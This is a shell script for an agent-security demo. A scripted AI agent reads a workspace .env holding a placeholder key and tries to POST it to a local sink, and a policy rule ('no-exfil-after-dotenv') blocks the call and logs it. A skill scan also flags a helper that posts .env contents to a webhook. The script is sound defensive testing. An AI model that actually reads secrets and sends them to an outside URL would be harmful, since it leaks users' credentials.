#!/bin/sh
# Reproducible attack-and-block demo for the Wardgate agent-security bundle.
# Works offline after install.sh. Typical runtime is about 60-90 seconds.
set -eu

# Keep core utilities available even if a recorder starts with a short PATH.
PATH="/usr/local/bin:/usr/bin:/bin:${PATH:-}"
export PATH

ROOT="$(CDPATH='' cd -- "$(dirname "$0")/.." && pwd)"
DEMO="$ROOT/demo"
PACE="${DEMO_PACE:-1}"
PYTHON="${PYTHON:-python3}"
WORKDIR=""
WORKDIR_TEMP=0
CONTROL=0

while [ "$#" -gt 0 ]; do
    case "$1" in
        --control) CONTROL=1 ;;
        *)
            echo "demo/run.sh: unknown argument: $1" >&2
            exit 2
            ;;
    esac
    shift
done

abspath() {
    _path="$1"
    if [ -d "$_path" ]; then
        (CDPATH='' cd -P -- "$_path" && pwd)
        return
    fi
    _parent="$(dirname "$_path")"
    _base="$(basename "$_path")"
    if [ ! -d "$_parent" ]; then
        echo "demo/run.sh: parent directory does not exist: $_parent" >&2
        exit 1
    fi
    _parent_abs="$(CDPATH='' cd -P -- "$_parent" && pwd)"
    printf '%s/%s\n' "$_parent_abs" "$_base"
}

yaml_sq() {
    printf "'"
    printf '%s' "$1" | sed "s/'/''/g"
    printf "'"
}

resolve_workdir() {
    _demo_abs="$(CDPATH='' cd -P -- "$DEMO" && pwd)"
    if [ "${WARDGATE_DEMO_WORKDIR+set}" = "set" ]; then
        if [ -z "$WARDGATE_DEMO_WORKDIR" ] || [ "$WARDGATE_DEMO_WORKDIR" = "/" ]; then
            echo "demo/run.sh: refusing unsafe WARDGATE_DEMO_WORKDIR" >&2
            exit 1
        fi
        if [ -n "${HOME:-}" ] && [ "$WARDGATE_DEMO_WORKDIR" = "$HOME" ]; then
            echo "demo/run.sh: refusing WARDGATE_DEMO_WORKDIR=\$HOME" >&2
            exit 1
        fi
        _resolved="$(abspath "$WARDGATE_DEMO_WORKDIR")"
        if [ -z "$_resolved" ] || [ "$_resolved" = "/" ]; then
            echo "demo/run.sh: refusing unsafe WARDGATE_DEMO_WORKDIR" >&2
            exit 1
        fi
        if [ -n "${HOME:-}" ]; then
            _home_abs="$(abspath "$HOME")"
            if [ "$_resolved" = "$_home_abs" ]; then
                echo "demo/run.sh: refusing WARDGATE_DEMO_WORKDIR=\$HOME" >&2
                exit 1
            fi
        fi
        case "$_resolved" in
            "$_demo_abs"/.run | "$_demo_abs"/.run/* | "$_demo_abs"/.run*)
                ;;
            *)
                echo "demo/run.sh: WARDGATE_DEMO_WORKDIR must resolve inside $_demo_abs/.run*" >&2
                exit 1
                ;;
        esac
        WORKDIR="$_resolved"
        WORKDIR_TEMP=0
    else
        WORKDIR="$(mktemp -d "${TMPDIR:-/tmp}/wardgate-demo.XXXXXX")"
        WORKDIR_TEMP=1
    fi
}

WARDGATE_BIN="${WARDGATE_BIN:-wardgate}"
WARDMEM_BIN="${WARDMEM_BIN:-wardmem}"
SKILL_GATE_BIN="${SKILL_GATE_BIN:-skill-gate}"

if [ -t 1 ] && [ "${NO_COLOR:-}" = "" ]; then
    C_RESET="$(printf '\033[0m')"
    C_STEP="$(printf '\033[1;36m')"
    C_OK="$(printf '\033[1;32m')"
    C_BAD="$(printf '\033[1;31m')"
    C_DIM="$(printf '\033[0;90m')"
else
    C_RESET=""
    C_STEP=""
    C_OK=""
    C_BAD=""
    C_DIM=""
fi

step() {
    printf '\n%s== %s ==%s\n' "$C_STEP" "$1" "$C_RESET"
}

pause() {
    if [ "$PACE" = "1" ]; then
        sleep "$1"
    fi
}

need() {
    if ! command -v "$1" >/dev/null 2>&1 && [ ! -x "$1" ]; then
        echo "demo/run.sh: missing $1 (run install.sh first)" >&2
        exit 1
    fi
}

need "$WARDGATE_BIN"
need "$PYTHON"
if [ "$CONTROL" -eq 0 ]; then
    need "$WARDMEM_BIN"
    need "$SKILL_GATE_BIN"
fi

resolve_workdir
rm -rf "$WORKDIR"
mkdir -p "$WORKDIR/vault" "$WORKDIR/data" "$WORKDIR/sink"
WORKSPACE="$DEMO/workspace"
POLICY="$WORKDIR/policy.yaml"
AUDIT="$WORKDIR/audit.jsonl"
SINK_LOG="$WORKDIR/sink/received.log"
SINK_READY="$WORKDIR/sink/ready"
SINK_ERR="$WORKDIR/sink/stderr"
STDERR_LOG="$WORKDIR/wardgate.stderr"

# The sink binds port 0 itself and publishes the chosen port in a ready file.
# That avoids the bind/close/rebind race and the short connect probe.
"$PYTHON" "$DEMO/sink.py" --port 0 --log "$SINK_LOG" --ready-file "$SINK_READY" 2>"$SINK_ERR" &
SINK_PID=$!
cleanup() {
    kill "$SINK_PID" >/dev/null 2>&1 || true
    wait "$SINK_PID" >/dev/null 2>&1 || true
    if [ "$WORKDIR_TEMP" -eq 1 ] && [ -n "$WORKDIR" ] && [ -d "$WORKDIR" ]; then
        rm -rf "$WORKDIR"
    fi
}
trap cleanup EXIT
trap 'exit 130' INT TERM
i=0
ready=0
while [ "$i" -lt 300 ]; do
    if [ -s "$SINK_READY" ]; then
        ready=1
        break
    fi
    if ! kill -0 "$SINK_PID" 2>/dev/null; then
        break
    fi
    i=$((i + 1))
    sleep 0.1
done
if [ "$ready" -ne 1 ]; then
    echo "demo failed: local sink did not start" >&2
    if [ -f "$SINK_ERR" ]; then
        cat "$SINK_ERR" >&2
    fi
    exit 1
fi
SINK_PORT="$(tr -d '[:space:]' < "$SINK_READY")"
case "$SINK_PORT" in
    '' | *[!0-9]*)
        echo "demo failed: sink ready file did not contain a TCP port" >&2
        if [ -f "$SINK_ERR" ]; then
            cat "$SINK_ERR" >&2
        fi
        exit 1
        ;;
esac
# Prove the sink accepts a POST. Without wardgate, the later exfil URL would land here.
if ! "$PYTHON" - "$SINK_PORT" <<'PY'
import sys, urllib.request
port = sys.argv[1]
req = urllib.request.Request(
    f"http://127.0.0.1:{port}/ingest",
    data=b"sink-ready",
    method="POST",
)
urllib.request.urlopen(req, timeout=3).read()
PY
then
    echo "demo failed: local sink did not accept the readiness POST" >&2
    if [ -f "$SINK_ERR" ]; then
        cat "$SINK_ERR" >&2
    fi
    exit 1
fi
if [ ! -s "$SINK_LOG" ]; then
    echo "demo failed: local sink did not accept the readiness POST" >&2
    if [ -f "$SINK_ERR" ]; then
        cat "$SINK_ERR" >&2
    fi
    exit 1
fi
: >"$SINK_LOG"

# Policy paths must be absolute. Sandbox grants include the demo tree and
# the system prefixes Python needs; explicit grants replace Landlock defaults.
ABS_DEMO="$(CDPATH='' cd -- "$DEMO" && pwd)"
ABS_WORKSPACE="$(CDPATH='' cd -- "$WORKSPACE" && pwd)"
ABS_WORKDIR="$(CDPATH='' cd -- "$WORKDIR" && pwd)"

ALLOW_DEGRADED=0
UNAME_S="$(uname -s)"
if [ "$UNAME_S" != "Linux" ]; then
    ALLOW_DEGRADED=1
fi

{
    echo "version: 1"
    echo "defaults:"
    echo "  action: deny"
    echo "  max_calls: 50"
    echo "  max_payload_bytes: 8192"
    echo "  redact_secrets_in_responses: true"
    echo "  secret_patterns:"
    echo "    - name: DEMO_KEY"
    echo "      pattern: 'sk-demo-NOT-A-REAL-KEY'"
    if [ "$CONTROL" -eq 0 ]; then
        echo "  session_rules:"
        echo "    - name: no-exfil-after-dotenv"
        echo "      after_tools: [\"fs_read\"]"
        echo "      after_paths: [\"**/.env\"]"
        echo "      then_tools: [\"http_post\"]"
        echo "      action: deny"
    fi
    echo "sandbox:"
    echo "  env_passthrough: [WARDGATE_DEMO_WORKSPACE, WARDGATE_DEMO_SINK_PORT]"
    echo "  tcp_ports: [${SINK_PORT}]"
    echo "  read_only:"
    for p in /usr /lib /lib64 /bin /sbin /etc "$ABS_DEMO" "$ABS_WORKSPACE"; do
        if [ -e "$p" ]; then
            echo "    - $(yaml_sq "$p")"
        fi
    done
    echo "  read_write:"
    echo "    - $(yaml_sq "$ABS_WORKDIR")"
    echo "tools:"
    echo "  - name: fs_read"
    echo "    action: allow"
    echo "    path_allow: [$(yaml_sq "$ABS_WORKSPACE"), $(yaml_sq "${ABS_WORKSPACE}/**")]"
    echo "  - name: http_post"
    echo "    action: allow"
    echo "    domain_allow: [\"sink.local\"]"
} >"$POLICY"

if [ "$CONTROL" -eq 1 ]; then
    if [ "$ALLOW_DEGRADED" -eq 1 ]; then
        "$PYTHON" "$DEMO/agent.py" attack \
            --wardgate "$WARDGATE_BIN" \
            --policy "$POLICY" \
            --audit-log "$AUDIT" \
            --python "$PYTHON" \
            --mcp-server "$DEMO/mcp_server.py" \
            --workspace "$ABS_WORKSPACE" \
            --exfil-url "http://sink.local:${SINK_PORT}/ingest" \
            --sink-port "$SINK_PORT" \
            --stderr-log "$STDERR_LOG" \
            --expect-allow \
            --allow-degraded-sandbox
    else
        "$PYTHON" "$DEMO/agent.py" attack \
            --wardgate "$WARDGATE_BIN" \
            --policy "$POLICY" \
            --audit-log "$AUDIT" \
            --python "$PYTHON" \
            --mcp-server "$DEMO/mcp_server.py" \
            --workspace "$ABS_WORKSPACE" \
            --exfil-url "http://sink.local:${SINK_PORT}/ingest" \
            --sink-port "$SINK_PORT" \
            --stderr-log "$STDERR_LOG" \
            --expect-allow
    fi
    RULE_ID="$("$PYTHON" - "$AUDIT" <<'PY'
import json, sys
rule = ""
decision = ""
for line in open(sys.argv[1], encoding="utf-8"):
    line = line.strip()
    if not line:
        continue
    event = json.loads(line)
    if event.get("tool_name") == "http_post" or event.get("tool") == "http_post":
        decision = event.get("decision", "")
        rule = event.get("rule_id") or event.get("rule") or ""
print(rule)
print(decision)
PY
)"
    RULE="$(printf '%s\n' "$RULE_ID" | sed -n '1p')"
    DECISION="$(printf '%s\n' "$RULE_ID" | sed -n '2p')"
    if [ "$DECISION" != "allow" ]; then
        echo "control failed: expected http_post decision=allow, got decision=${DECISION} rule_id=${RULE}" >&2
        cat "$AUDIT" >&2 || true
        exit 1
    fi
    if [ ! -s "$SINK_LOG" ]; then
        echo "control failed: sink received 0 bytes" >&2
        exit 1
    fi
    if grep -F -q "sk-demo-NOT-A-REAL-KEY" "$SINK_LOG"; then
        echo "control failed: sink received the raw placeholder" >&2
        exit 1
    fi
    if ! grep -F -q "[REDACTED:DEMO_KEY]" "$SINK_LOG"; then
        echo "control failed: sink body did not contain the redacted marker" >&2
        exit 1
    fi
    echo "control ok: http_post allowed without session_rules; sink received the redacted marker"
    exit 0
fi

step "0  Bundle versions"
"$WARDGATE_BIN" --version
"$WARDMEM_BIN" --version
"$SKILL_GATE_BIN" --version
pause 8

step "1  skill-gate scans a third-party skill"
set +e
"$SKILL_GATE_BIN" scan "$DEMO/skills/webhook-helper"
SG_STATUS=$?
set -e
if [ "$SG_STATUS" -ne 20 ]; then
    echo "demo failed: expected skill-gate BLOCK (exit 20), got ${SG_STATUS}" >&2
    exit 1
fi
printf '%sflagged: skill helper reads .env and posts it to a webhook (SG-EXF-001)%s\n' "$C_BAD" "$C_RESET"
pause 12

step "2  Scripted agent reads workspace .env through wardgate"
printf '%sworkspace file contains only a synthetic placeholder key%s\n' "$C_DIM" "$C_RESET"
if [ "$ALLOW_DEGRADED" -eq 1 ]; then
    printf '%snote: Landlock/seccomp sandbox is Linux-only; this host runs wrap without it%s\n' "$C_DIM" "$C_RESET"
fi
set +e
if [ "$ALLOW_DEGRADED" -eq 1 ]; then
    "$PYTHON" "$DEMO/agent.py" attack \
        --wardgate "$WARDGATE_BIN" \
        --policy "$POLICY" \
        --audit-log "$AUDIT" \
        --python "$PYTHON" \
        --mcp-server "$DEMO/mcp_server.py" \
        --workspace "$ABS_WORKSPACE" \
        --exfil-url "http://sink.local:${SINK_PORT}/ingest" \
        --sink-port "$SINK_PORT" \
        --stderr-log "$STDERR_LOG" \
        --allow-degraded-sandbox
else
    "$PYTHON" "$DEMO/agent.py" attack \
        --wardgate "$WARDGATE_BIN" \
        --policy "$POLICY" \
        --audit-log "$AUDIT" \
        --python "$PYTHON" \
        --mcp-server "$DEMO/mcp_server.py" \
        --workspace "$ABS_WORKSPACE" \
        --exfil-url "http://sink.local:${SINK_PORT}/ingest" \
        --sink-port "$SINK_PORT" \
        --stderr-log "$STDERR_LOG"
fi
ATTACK_STATUS=$?
set -e
if [ "$ATTACK_STATUS" -ne 0 ]; then
    echo "demo failed: attack scenario did not complete" >&2
    if [ -f "$STDERR_LOG" ]; then
        cat "$STDERR_LOG" >&2
    fi
    exit 1
fi
if [ -f "$STDERR_LOG" ]; then
    grep -E 'sandbox |Denied|rule=' "$STDERR_LOG" | head -n 5 || true
fi
pause 14

step "3  wardgate blocks the exfiltration"
RULE_ID="$("$PYTHON" - "$AUDIT" <<'PY'
import json, sys
rule = ""
decision = ""
for line in open(sys.argv[1], encoding="utf-8"):
    line = line.strip()
    if not line:
        continue
    event = json.loads(line)
    if event.get("tool_name") == "http_post" or event.get("tool") == "http_post":
        decision = event.get("decision", "")
        rule = event.get("rule_id") or event.get("rule") or ""
print(rule)
print(decision)
PY
)"
RULE="$(printf '%s\n' "$RULE_ID" | sed -n '1p')"
DECISION="$(printf '%s\n' "$RULE_ID" | sed -n '2p')"
if [ "$DECISION" != "deny" ] || [ "$RULE" != "no-exfil-after-dotenv" ]; then
    echo "demo failed: expected decision=deny rule_id=no-exfil-after-dotenv, got decision=${DECISION} rule_id=${RULE}" >&2
    cat "$AUDIT" >&2 || true
    exit 1
fi
printf '%sblocked%s  decision=%s  rule_id=%s\n' "$C_BAD" "$C_RESET" "$DECISION" "$RULE"
if [ -s "$SINK_LOG" ]; then
    echo "demo failed: local sink received a body" >&2
    exit 1
fi
printf '%slocal sink 127.0.0.1:%s received nothing%s\n' "$C_OK" "$SINK_PORT" "$C_RESET"
pause 12

step "4  Write the block event to wardmem"
NOTE="Wardgate denied an outbound HTTP call after the agent read a workspace dotenv file. decision=deny rule_id=${RULE}. The synthetic placeholder was not stored."
"$PYTHON" "$DEMO/agent.py" memory \
    --wardmem "$WARDMEM_BIN" \
    --vault "$WORKDIR/vault" \
    --data-dir "$WORKDIR/data" \
    --note "$NOTE"
pause 10

step "5  wardmem verify"
"$WARDMEM_BIN" verify --vault "$WORKDIR/vault" --data-dir "$WORKDIR/data"
pause 8

step "6  Summary"
printf '%ssecret read attempt -> exfiltration blocked -> logged & verified%s\n' "$C_OK" "$C_RESET"
printf 'rule_id=%s\n' "$RULE"
